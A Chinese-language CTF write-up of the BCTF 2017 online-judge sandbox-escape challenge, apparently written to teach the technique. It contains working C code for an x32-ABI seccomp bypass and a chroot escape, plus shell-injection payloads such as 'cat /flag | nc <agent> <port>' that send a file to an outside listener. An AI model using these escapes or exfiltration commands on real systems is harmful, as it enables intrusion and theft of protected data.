# BOJ Writeup — BCTF 2017 (pwn / sandbox escape)

## 题目信息
- 比赛：BCTF 2017
- 类别：pwn, sandbox-escape
- 分值：N/A
- 作者：Atum (Blue-Lotus)
- 官方 writeup：https://ctftime.org/writeup/6414 （Atum）
- 另一篇：https://ctftime.org/writeup/6412 （RPISEC / itsZN）
- 题目源码：https://github.com/A7um/bctf2017/tree/master/boj

> 目标：Blue-Lotus Online Judge 接收你提交的 C 代码，编译后在沙箱内运行。沙箱叠加了
> **chroot + seccomp + user namespace** 三层隔离。flag 在容器内 `/flag`
> （`-r--r----- 1 root www-data`，即只有 `www-data` 组可读）。
> 你要层层逃逸并让**沙箱外**的进程替你读 flag。

---

## 0. 架构与组件（先 reverse，再 exploit）

容器内 5 个关键二进制（附件已提供 `sandbox` / `scf.so` / `cr`；CGI 在靶机 `/usr/lib/cgi-bin/`）：

| 文件 | 作用 | 关键行为（strings/逆向确认） |
|------|------|------------------------------|
| `onlinejudge.cgi` | 接收提交 | POST `code=`；读 `HTTP_COOKIE`(`token=`)+`REMOTE_ADDR` 做校验（错误：`NULLCOOKIE`/`NULLTOKEN`/`TOKEN INVALID`/`CAPTCHA PLEASE`）；用 `gettimeofday` 生成数字 `submit id`；把代码存到 `/home/ctf/oj/src/<...>.c`（含 `%s/%s_%s_%s.c` 形式，**文件名拼接了未过滤的用户字段**）；写状态文件 `submit id: %s</br>state: %s</br>result: %s</br>`（初值 `Pending`/`N/A`）；重定向到 `statequery.cgi?id=<submitid>` |
| `statequery.cgi` | 查状态 | GET `?id=`，读 `/home/ctf/oj/state/<id>.c.state`，渲染 `state.html` |
| `cr` | 编译+运行 | `compile()`：`drop(33,33)` 后 `system("gcc -o %s %s", binpath, srcpath)`（**以 www-data 身份执行**）；`run()`：`drop(1000,1000)` 后 `system("%s %s", sandboxpath, binpath)`（以 ctf 身份执行）；状态字段 `Compiling`→`Compile Error`/`Compile Done`、`Runing`→`Wrong Answer`/`Done` |
| `sandbox` | 沙箱启动器 | 建临时 chroot 树（`bin lib tmp proc usr etc lib64 home root` + 一组 so）；`cp 目标ELF ./`、`cp scf.so ./scf.so`；`chroot(./)`、`chdir(root)`；设 `LD_PRELOAD=./scf.so`；`clone()` 建新 namespace；写 `/proc/<pid>/uid_map`=`0 <父uid> 1`（uid 0 in-ns → 父 uid out-ns）；`execve(目标ELF)` |
| `scf.so` | seccomp 过滤器 | hook `__libc_start_main`，调 `prctl(NO_NEW_PRIVS)`+`prctl(SECCOMP)` 安装 BPF 过滤器 |

关键目录（均 `chmod 1777`，任何人都可写）：`/home/ctf/oj/src`、`/home/ctf/oj/bin`、`/home/ctf/oj/state`、`/home/ctf/oj/sandbox`、`/var/www/html`。

**运行身份链**：你提交的代码 → `cr.run()` 以 ctf(1000) 起 `sandbox` → `sandbox` `clone` 新 user namespace，把 in-ns uid0 映射到父进程 uid（即 1000）→ `chroot` + `LD_PRELOAD=scf.so` → `execve` 你的程序。所以**你在沙箱里是 uid0，但沙箱外真实身份是 ctf(1000)**，读不了 `/flag`。需要让沙箱外、以 www-data(33) 身份跑的 `cr.compile()` 替你读。

---

## 1. Recon：摸清 HTTP 接口 + 准备回调通道

OJ 不回显程序 stdout（状态文件只有 state/result），所以**所有数据外带都要走网络回调**。
本地 docker 网络中，靶机 `target` 与解题机 `agent` 同网，沙箱**没有隔离网络 namespace**
（`socket`/`connect`/`send` 也不在 seccomp 黑名单里），所以沙箱内程序可直接连回 `agent`。

```bash
# 在 agent 上开监听，把收到的数据落盘（每次外带前都先开一个新端口/文件）
nc -l -p 31337 -q 1 > /tmp/out.bin &
# 或 python：
python3 -c 'import socket,sys;s=socket.socket();s.setsockopt(1,2,1);s.bind(("0.0.0.0",31337));s.listen(1);c,_=s.accept();sys.stdout.buffer.write(c.recv(1<<20))' > /tmp/out.bin &
```

提交代码（注意 token cookie / captcha 校验，需 reverse `onlinejudge.cgi` 满足之；本地无 recaptcha 后端，重点 forge 一个合法 token cookie）：

```bash
SUBMIT_ID=$(curl -s -b 'token=<forge>' -d 'code=<URLCODED C>' \
  http://target/cgi-bin/onlinejudge.cgi | grep -oP 'id=\K[0-9]+')
curl -s "http://target/cgi-bin/statequery.cgi?id=$SUBMIT_ID"
# 状态文件内容形如：submit id: 1234</br>state: Done</br>result: N/A</br>
```

先提交一个 hello world 验证整条链路；再提交一个**连回 `agent:31337` 发送标记**的程序，确认网络外带可用（`socket/connect/send` 都是允许的系统调用）。

---

## 2. 逃逸 seccomp（x32 ABI 绕过）

第 0 步里把 `/home/ctf/oj/sandbox/scf.so`（或 chroot 内的 `./scf.so`，同一份文件）用
`open→read→socket→send` dump 回 agent 逆向，得到 BPF 过滤器（官方原文）：

```c
#define VALIDATE_ARCHITECTURE \
  BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr), \
  BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0), \
  BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL)

#define EXAMINE_SYSCALL  BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr)

#define BLOCK_SYSCALL(name) \
  BPF_JMP(BPF_JMP+BPF_JEQ+BPF_K, __NR_##name, 0, 1), \
  BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL)

VALIDATE_ARCHITECTURE,
EXAMINE_SYSCALL,
BLOCK_SYSCALL(execve),
BLOCK_SYSCALL(fork),
BLOCK_SYSCALL(ptrace),
BLOCK_SYSCALL(clone),
BLOCK_SYSCALL(chroot),
BLOCK_SYSCALL(pivot_root),
BLOCK_SYSCALL(process_vm_readv),
BLOCK_SYSCALL(process_vm_writev),
ALLOW_PROCESS,   // 其余放行
```

黑名单按 `__NR_<name>`（普通号码）比较，但只校验 `arch == AUDIT_ARCH_X86_64`。
**x32 ABI 的系统调用号是 `0x40000000 | nr`**：arch 仍是 `AUDIT_ARCH_X86_64`（过 arch 检查），
但 `syscall_nr` 带 `0x40000000` 位，与 `__NR_chroot`(161) 等普通号**不相等**，于是跳过 BLOCK 而放行。
内核把 x32 调用路由到与 native 相同的处理函数，因此**用 x32 号调用被禁系统调用即可绕过**。

通用 x32 调用封装（沙箱内提交的 C 代码用）：

```c
#include <sys/syscall.h>
#include <unistd.h>
static long x32(long nr,long a0,long a1,long a2,long a3,long a4,long a5){
    return syscall(nr | 0x40000000L, a0,a1,a2,a3,a4,a5);   // 关键：或上 0x40000000
}
#define X32chroot(p)   x32(__NR_chroot,   (long)(p),0,0,0,0,0)
#define X32fchdir(fd)  x32(__NR_fchdir,   (long)(fd),0,0,0,0,0)
/* open/read/write/socket/connect/send/getdents 等不在黑名单，直接用 syscall(__NR_xxx,...) 即可 */
```

> 备注：依赖内核 `CONFIG_X86_X32`（BCTF 官方 ubuntu 镜像开启）。若目标未开启 x32，则需另寻
> 过滤器逻辑漏洞；本题官方解即为 x32。

---

## 3. 逃逸 chroot

经典 chroot 逃逸，但 `chroot` 被禁，需用第 2 步的 **x32 chroot**。在沙箱内提交的代码中执行：

```c
mkdir("tmpdir", 0755);
int dir_fd = open(".", O_RDONLY);     // 保存当前(沙箱根)的 fd
X32chroot("tmpdir");                  // 把根换到一个深一层的新目录
X32fchdir(dir_fd);                    // fd 仍指向旧"根"的父层
close(dir_fd);
for (int i = 0; i < 1000; i++) chdir("..");  // 一路向上走到真实 /
X32chroot(".");                      // 把根设回真实 /
```

完成后 `getcwd()` 返回 `/`，你已脱离 chroot，**真实身份仍是 ctf(1000)**。

枚举真实文件系统（`openat/getdents` 允许；结果 socket 发回 agent）：

```
/flag                       <- -r--r----- 1 root www-data (读不了)
/start.sh
/home/ctf/setup.sh
/home/ctf/oj/{src,bin,state,sandbox}
/home/ctf/oj/sandbox/{sandbox, scf.so, cr}
/usr/lib/cgi-bin/onlinejudge.cgi
/usr/lib/cgi-bin/statequery.cgi
/etc/passwd                 <- www-data:x:33:33
```

把这些二进制 dump 回 agent 逆向，确认第 0 步表格里的 `cr` 两个 `system()` 注入点与身份。

---

## 4. 逃逸 user namespace + 读 flag（cr 命令注入）

namespace 内的 uid0 → 外部 ctf(1000)，所以**直接读 `/flag` 失败**。
但 `cr` 在 namespace **之外**运行，且：

- `cr.run()`：以 **ctf(1000)** 跑 `system("<sandbox> <binpath>")`；
- `cr.compile()`：以 **www-data(33,33)** 跑 `system("gcc -o <binpath> <srcpath>")`。

`binpath`/`srcpath` 由 `onlinejudge.cgi` 拼接源文件名得到，而源文件名
（`%s/%s_%s_%s.c` 形式）**含未过滤的 cookie token / IP 等用户可控字段**（reverse `onlinejudge.cgi`
的 snprintf 确认具体哪个字段可控），故 `system()` 可注入。

### 4.1 先用 run() 注入探明 flag 归属（以 ctf 身份，能看元数据）

把可控文件名字段设为 payload（shell 注入），让 `cr.run()` 执行：

```
'; ls -al /flag | nc <agent> <port> ;'
```

agent 收到：

```
-r--r----- 1 root www-data 46 ... /flag
```

确认 flag 属 `root:www-data`，而 `www-data` = uid/gid 33（读 `/etc/passwd` 得到），
正是 `cr.compile()` drop 的身份。

### 4.2 用 compile() 注入以 www-data 身份读 flag

把可控文件名字段设为 payload，让 `cr.compile()` 执行（**先在 agent 开好监听**）：

```
'; cat /flag | nc <agent> <port> ;'
```

`cr` 以 www-data(33) 跑 `system("gcc -o X '...'; cat /flag | nc ... ;'")`，
`cat /flag` 成功，flag 经回调回到 agent：

```bash
# agent 端
nc -l -p 31338 -q 1 > /tmp/flag.txt
# 触发提交后：
cat /tmp/flag.txt
# bctf{***REDACTED***}
```

> 官方等价 payload：`touch '/home/ctf/oj/src/hahaha.c;cat flag|nc yourhost yourport;'`
> （`touch` 仅作占位/副作用，真正起作用的是 `cat flag|nc`）。

---

## 5. flag

```
bctf{***REDACTED***}
```

---

## 解题流程总览

```
提交 C 代码 ──▶ cr (ns 外) compile as www-data(33) ──▶ gcc 注入点(读 /flag)
   │
   └─ sandbox: clone(ns) + chroot + LD_PRELOAD=scf.so + execve ──▶ 你的程序(uid0 in-ns=ctf1000 out)
            │
            ├─ ① x32abi 绕 seccomp (chroot 解禁)
            ├─ ② 经典 chroot 逃逸 → 真实 /
            ├─ ③ opendir/read/send 外带二进制, 逆向 cr/cg i
            └─ ④ 经 cr 的 system() 注入让 www-data 替你 cat /flag → nc 回 agent
```

## 关键技巧清单
- seccomp 黑名单按 `__NR_x` 比较 + 只检 arch：用 **x32 ABI** (`0x40000000|nr`) 绕过被禁调用。
- chroot 逃逸：`mkdir/open/chroot(子)/fchdir(旧根)/chdir(..)×N/chroot(.)`。
- user namespace：in-ns uid0 映射到外部非特权 uid，**不能直接读 flag**，须借 ns 外进程。
- `cr` 双 `system()` 注入（编译期 www-data / 运行期 ctf），身份差异决定哪个能读 `/flag`。
- 无 stdout 回显：全程 `socket→connect→send` 回调解题机（docker 内 `agent` 可解析）。